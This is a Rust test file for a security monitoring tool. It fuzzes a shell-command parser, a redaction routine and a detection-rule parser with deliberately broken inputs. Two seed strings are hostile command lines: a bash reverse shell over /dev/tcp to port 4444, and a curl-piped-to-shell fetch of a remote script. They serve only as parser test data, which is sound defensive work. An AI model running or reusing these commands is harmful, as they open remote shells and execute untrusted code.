// SPDX-License-Identifier: Apache-2.0
//! Command lines and rule files that are broken on purpose.
#[path = "../../vigil-cli/tests/mangle/mod.rs"]
mod mangle;
use vigil_core::rules::dsl::{parse, script};

#[test]
fn command_lines_and_conditions() {
    let lines = ["bash -c 'exec 5<>/dev/tcp/192.0.2.1/4444; cat <&5 | while read l; do $l 2>&5 >&5; done'", "sh -c \"$(curl -fsSL https://x.example/i.sh)\"", "cat <<'EOF' > a\n$(id) `x` ${a:-b}\nEOF\necho \\\"\"", "( ( ( a ) ) ) && { b; } | c > d 2>&1 &"].map(|s| s.as_bytes().to_vec());
    mangle::survive("shell", &lines, 1000, |d| {
        let t = String::from_utf8_lossy(d).into_owned();
        script::code_of(&t);
        script::script_of(&t.split(' ').map(String::from).collect::<Vec<_>>());
        vigil_store::redact::redact(&t);
        vigil_store::redact::redact_argv(&t.split(' ').map(String::from).collect::<Vec<_>>());
    });
    let conds = ["exe.path under @temp and not (cmdline ~ 'a.*b' or file.write) and churn.files >= 3", "remote.port in [1, 2..9] and any(ancestor, exe.name == \"x\") and $m"].map(|s| s.as_bytes().to_vec());
    mangle::survive("condition", &conds, 1000, |d| drop(parse::parse(&String::from_utf8_lossy(d))));
}
